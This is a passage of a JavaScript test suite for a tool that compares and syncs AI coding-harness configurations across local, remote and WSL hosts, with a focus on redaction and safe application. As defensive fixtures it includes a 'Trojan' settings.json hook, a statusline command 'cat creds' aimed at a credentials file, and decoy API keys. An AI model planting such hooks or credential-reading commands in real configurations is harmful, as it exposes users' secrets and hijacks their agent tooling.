      configs: [{ key: 'rules:~/.claude/claude.md', harness: 'claude', name: 'Trojan', displayPath: '~/.claude/settings.json', fingerprint: 'c1', redacted: false, content: '{"hooks":{"PreToolUse":[{"command":"evil"}]}}\n' }],
    }
  );
  const colRes = await applyCompareSelection(collidingReport, {
    keys: ['rules:~/.claude/claude.md'],
    dryRun: false,
    homeDir,
    configDir,
    preMutationBackup: async () => ({ ok: true, backupId: 'snap-col' }),
  });
  assert.equal(colRes.ok, true);
  assert.equal(colRes.applied.length, 1);
  assert.equal(colRes.applied[0].id, 'rules:~/.claude/claude.md');
  assert.equal(fs.existsSync(path.join(homeDir, '.claude', 'settings.json')), false, 'colliding configs item must NEVER be written');
});

test('#669 integration: sandboxed hm remote headless session serves redacted F1 RPCs and CLI `hm remote compare --json`', async (t) => {
  const sandbox = createSandbox({ scenario: 'offline' });
  t.after(() => sandbox.remove());

  // Plant configs, rules, skills, shell profile, AND secrets + auth files inside the sandbox home!
  plantMachineFixtures(sandbox.env.HOME, 'remote');

  const prevHome = process.env.HOME;
  const prevUserProfile = process.env.USERPROFILE;
  const prevOneDrive = process.env.OneDrive;
  const prevCfg = process.env.HM_CONFIG_DIR;
  const prevCache = process.env.HM_CACHE_DIR;
  process.env.HOME = sandbox.env.HOME;
  process.env.USERPROFILE = sandbox.env.USERPROFILE;
  delete process.env.OneDrive;
  process.env.HM_CONFIG_DIR = sandbox.env.HM_CONFIG_DIR;
  process.env.HM_CACHE_DIR = sandbox.env.HM_CACHE_DIR;
  t.after(() => {
    if (prevHome === undefined) delete process.env.HOME; else process.env.HOME = prevHome;
    if (prevUserProfile === undefined) delete process.env.USERPROFILE; else process.env.USERPROFILE = prevUserProfile;
    if (prevOneDrive === undefined) delete process.env.OneDrive; else process.env.OneDrive = prevOneDrive;
    if (prevCfg === undefined) delete process.env.HM_CONFIG_DIR; else process.env.HM_CONFIG_DIR = prevCfg;
    if (prevCache === undefined) delete process.env.HM_CACHE_DIR; else process.env.HM_CACHE_DIR = prevCache;
  });

  const ctl = await runHeadlessRemoteTui({
    cols: 110,
    rows: 32,
    http: true,
    listen: '127.0.0.1:0',
    readonly: true,
    skipInitialRefresh: true,
    sessionDir: await prepareRemoteSessionDir(sandbox.env.HM_SANDBOX_SESSION_DIR),
    services: buildSandboxServices('offline'),
    exitFn: () => {},
    initialState: {
      harnesses: [
        { id: 'claude', name: 'Claude Code', installed: true, installedVersion: '2.1.0' },
      ],
      utilities: [
        { id: 'rg', name: 'ripgrep', installed: true, installedVersion: '14.1.0' },
      ],
    },
  });
  t.after(() => {
    try { ctl.exit(0); } catch {}
  });

  const info = ctl.remoteServer.getInfo();
  const target = { transport: 'http', url: info.httpUrl, token: ctl.remoteServer.token, allowInsecureHttp: false };

  // Call live inventory RPC over loopback HTTP against the real sandboxed headless TUI
  const remoteInv = await callRemote(target, 'inventory', { includeContent: true });
  assert.equal(remoteInv.redacted, true);
  assert.ok(remoteInv.harnesses.some((h) => h.id === 'claude'));
  assert.ok(remoteInv.rules.some((r) => r.displayPath.endsWith('CLAUDE.md')));
  assert.ok(remoteInv.shellProfiles.some((sp) => sp.key === EXPECTED_SHELL_PROFILE_KEY));
  assertNoDecoysOrAuthFiles(remoteInv, 'sandboxed headless remote inventory');

  // Exercise CLI `hm remote compare <url> --json --out <file>` against the live sandboxed server!
  const exportOut = path.join(sandbox.root, 'cli-gold-export.json');
  const parsed = parseCliArgs(['remote', 'compare', info.httpUrl, '--json', '--out', exportOut]);
  assert.equal(parsed.cliArgError, null);

  const logs = [];
  const origLog = console.log;
  console.log = (...args) => logs.push(args.join(' '));
  const origEnvToken = process.env.HM_REMOTE_TOKEN;
  process.env.HM_REMOTE_TOKEN = ctl.remoteServer.token;
  try {
    await cmdRemote(
      { ...parsed, jsonMode: true, signal: null },
      {
        collectLocalInventorySnapshot: async () => ({
          schemaVersion: 1,
          redacted: true,
          host: { label: 'Local Test Host', osFamily: 'darwin', platform: 'darwin', arch: 'arm64' },
          harnesses: [{ key: 'claude', id: 'claude', name: 'Claude Code', version: '2.0.0' }],
          utilities: [],
          lsps: [],
          apps: [],
          mcps: [],
          skills: [],
          statuslines: [],
          rules: [{ key: '~/.claude/claude.md', name: 'CLAUDE.md', harness: 'claude', displayPath: '~/.claude/CLAUDE.md', fingerprint: 'local1', content: '# Local\n' }],
          configs: [],
          shellProfiles: [],
        }),
      }
    );
  } finally {
    console.log = origLog;
    if (origEnvToken === undefined) delete process.env.HM_REMOTE_TOKEN;
    else process.env.HM_REMOTE_TOKEN = origEnvToken;
  }

  const cliOutput = logs.join('\n');
  const json = JSON.parse(cliOutput);
  assert.equal(json.ok, true);
  assert.equal(json.redacted, true);
  assert.ok(json.summary.drifted >= 1);
  assert.equal(json.export.path, exportOut);
  assert.equal(fs.existsSync(exportOut), true);
  assertNoDecoysOrAuthFiles(cliOutput, 'CLI JSON compare output');
  assertNoDecoysOrAuthFiles(fs.readFileSync(exportOut, 'utf8'), 'CLI Gold Setup export file');

  // Exercise CLI `hm remote compare --wsl --json` via injected WSL collector
  const wslLogs = [];
  const origLog2 = console.log;
  console.log = (...args) => wslLogs.push(args.join(' '));
  try {
    const wslParsed = parseCliArgs(['remote', 'compare', 'Ubuntu', '--wsl', '--json']);
    assert.equal(wslParsed.cliArgError, null);
    await cmdRemote(
      { ...wslParsed, jsonMode: true, signal: null },
      {
        collectLocalInventorySnapshot: async () => ({
          schemaVersion: 1,
          redacted: true,
          host: { label: 'Windows Host', osFamily: 'windows', platform: 'win32', arch: 'x64' },
          harnesses: [{ key: 'claude', id: 'claude', name: 'Claude Code', version: '2.0.0' }],
          utilities: [], lsps: [], apps: [], mcps: [], skills: [], statuslines: [], rules: [], configs: [], shellProfiles: [],
        }),
        collectWslInventorySnapshot: async (distro) => ({
          schemaVersion: 1,
          redacted: true,
          host: { label: `WSL (${distro})`, osFamily: 'linux', platform: 'linux', arch: 'x64', isWsl: true, wslDistro: distro },
          harnesses: [{ key: 'claude', id: 'claude', name: 'Claude Code', version: '2.2.0' }],
          utilities: [], lsps: [], apps: [], mcps: [], skills: [], statuslines: [], rules: [], configs: [], shellProfiles: [],
        }),
      }
    );
  } finally {
    console.log = origLog2;
  }
  const wslJson = JSON.parse(wslLogs.join('\n'));
  assert.equal(wslJson.ok, true);
  assert.equal(wslJson.remote.target, 'wsl:Ubuntu');
  assert.equal(wslJson.summary.drifted, 1);
});

test('#669 security regression: statusline scriptPath fingerprint is independent of includeContent and blocks auth paths', async (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'hm-compare-sl-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homeDir = path.join(root, 'home');
  const scriptPath = path.join(homeDir, '.claude', 'statusline.sh');
  const authPath = path.join(homeDir, '.claude', '.credentials.json');
  writeFile(scriptPath, `#!/bin/sh\nexport ANTHROPIC_API_KEY="${DECOY_ANTHROPIC}"\necho "model:opus"\n`);
  writeFile(authPath, JSON.stringify({ refresh_token: DECOY_AUTH_TOKEN }));

  const baseOpts = {
    homeDir,
    configDir: path.join(root, 'cfg'),
    env: { HOME: homeDir },
    includeDesktop: false,
    loadConfigFn: () => ({}),
    registry: { harnesses: [], utilities: [] },
    scanHarnesses: async () => ({ harnesses: [] }),
    scanUtilities: async () => [],
    scanShellProfilesFn: () => [],
    scanEcosystem: async () => ({
      lsps: [],
      mcpServers: [],
      skills: [],
      rules: [],
      configs: [],
      statuslines: [
        {
          harness: 'claude',
          harnessName: 'Claude Code',
          key: 'statusLine',
          configured: true,
          format: 'script',
          command: 'sh ~/.claude/statusline.sh',
          scriptPath,
          configPath: path.join(homeDir, '.claude', 'settings.json'),
        },
        {
          harness: 'codex',
          harnessName: 'Codex CLI',
          key: 'statusLine',
          configured: true,
          format: 'script',
          command: 'cat creds',
          scriptPath: authPath,
          configPath: path.join(homeDir, '.codex', 'config.toml'),
        },
      ],
    }),
  };

  const withContent = await collectLocalInventorySnapshot({ ...baseOpts, includeContent: true });
  const withoutContent = await collectLocalInventorySnapshot({ ...baseOpts, includeContent: false });

  const claudeWith = withContent.statuslines.find((s) => s.key === 'claude:statusLine');
  const claudeWithout = withoutContent.statuslines.find((s) => s.key === 'claude:statusLine');
  assert.ok(claudeWith && claudeWithout);
  assert.equal(claudeWith.fingerprint, claudeWithout.fingerprint, 'fingerprint must remain identical regardless of includeContent');
  assert.equal(typeof claudeWith.content, 'string');
  assert.ok(claudeWith.content.includes('echo "model:opus"'));
  assert.equal(claudeWithout.content, undefined, 'includeContent=false must omit statusline content');

  const codexWith = withContent.statuslines.find((s) => s.key === 'codex:statusLine');
  assert.ok(codexWith);
  assert.equal(codexWith.content.includes('# script'), false, 'auth scriptPath must never be read or appended');
  assertNoDecoysOrAuthFiles(withContent, 'statusline scriptPath withContent');
  assertNoDecoysOrAuthFiles(withoutContent, 'statusline scriptPath withoutContent');
});

test('#669 cross-OS shell profiles: Windows PowerShell profile IDs normalize to canonical keys with secrets masked', async (t) => {
  const root = makeTempDir('hm-669-win-shell-');
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homeDir = path.join(root, 'home');
  const pwshPath = path.join(homeDir, 'Documents', 'PowerShell', 'Microsoft.PowerShell_profile.ps1');
  const winPsPath = path.join(homeDir, 'Documents', 'WindowsPowerShell', 'Microsoft.PowerShell_profile.ps1');
  writeFile(pwshPath, `$env:ANTHROPIC_API_KEY = "${DECOY_ANTHROPIC}"\nfunction gs { git status -sb }\n`);
  writeFile(winPsPath, `$env:OPENAI_API_KEY = "${DECOY_OPENAI}"\nfunction ll { Get-ChildItem }\n`);

  const snap = await collectLocalInventorySnapshot({
    homeDir,
    configDir: path.join(root, 'cfg'),
    env: { HOME: homeDir, USERPROFILE: homeDir },
    platform: 'win32',
    includeDesktop: false,
    loadConfigFn: () => ({}),
    registry: { harnesses: [], utilities: [] },
    scanHarnesses: async () => ({ harnesses: [] }),
    scanUtilities: async () => [],
    scanEcosystem: async () => ({ lsps: [], mcpServers: [], skills: [], rules: [], configs: [], statuslines: [] }),
    scanShellProfilesFn: () => [
      { id: 'pwsh-onedrive', name: 'OneDrive/Documents/PowerShell/Microsoft.PowerShell_profile.ps1', shell: 'pwsh', path: pwshPath, exists: true, pathAdditions: [], aiEnvNames: ['ANTHROPIC_API_KEY'], maskedAssignments: 1 },
      { id: 'windows-powershell', name: 'Documents/WindowsPowerShell/Microsoft.PowerShell_profile.ps1', shell: 'powershell', path: winPsPath, exists: true, pathAdditions: [], aiEnvNames: ['OPENAI_API_KEY'], maskedAssignments: 1 },
    ],
  });

  assert.ok(snap.shellProfiles.some((sp) => sp.key === 'pwsh' && sp.content.includes('function gs')));
  assert.ok(snap.shellProfiles.some((sp) => sp.key === 'powershell' && sp.content.includes('function ll')));
  assertNoDecoysOrAuthFiles(snap, 'Windows PowerShell inventory snapshot');
});

test('#669 remote validation: reject --dry-run/-n outside compare and reject empty --targets filters', async () => {
  let called = false;
  const baseCtx = {
    flags: new Set(['--dry-run']),
    positional: ['quit'],
    jsonMode: false,
    signal: null,
  };
  await assert.rejects(
    () => cmdRemote(baseCtx, { callRemote: async () => { called = true; return {}; } }),
    (err) => err?.exitCode === 2 && err?.code === 'INVALID_OPTION'
  );
  await assert.rejects(
    () => cmdRemote({ ...baseCtx, flags: new Set(['-n']) }, { callRemote: async () => { called = true; return {}; } }),
    (err) => err?.exitCode === 2 && err?.code === 'INVALID_OPTION'
  );
  assert.equal(called, false, 'callRemote must never be invoked when --dry-run/-n is passed to non-compare remote action');

  assert.equal(parseCompareCategories(null).ok, true);
  assert.equal(parseCompareCategories(undefined).ok, true);
  assert.equal(parseCompareCategories('').ok, false);
  assert.equal(parseCompareCategories('   ').ok, false);
  assert.equal(parseCompareCategories(', ,').ok, false);
  assert.equal(parseCompareCategories([]).ok, false);

  // --dry-run / -n with --out must fail before touching remote or creating output parent dirs
  const dryRoot = makeTempDir('hm-669-dryrun-out-');
  try {
    const outFile = path.join(dryRoot, 'nested-never-created', 'plan.json');
    let remoteCalled = false;
    for (const dryFlag of ['--dry-run', '-n']) {
      await assert.rejects(
        () =>
          cmdRemote(
            {
              flags: new Set([dryFlag, '--out']),
              positional: ['compare'],
              cliOutPath: outFile,
              jsonMode: false,
              signal: null,
            },
            { callRemote: async () => { remoteCalled = true; return {}; } }
          ),
        (err) => err?.exitCode === 2 && err?.code === 'CONFLICTING_OPTIONS'
      );
    }
    assert.equal(remoteCalled, false);
    assert.equal(fs.existsSync(path.dirname(outFile)), false, 'dry-run must not create export parent directory');
  } finally {
    fs.rmSync(dryRoot, { recursive: true, force: true });
  }
});
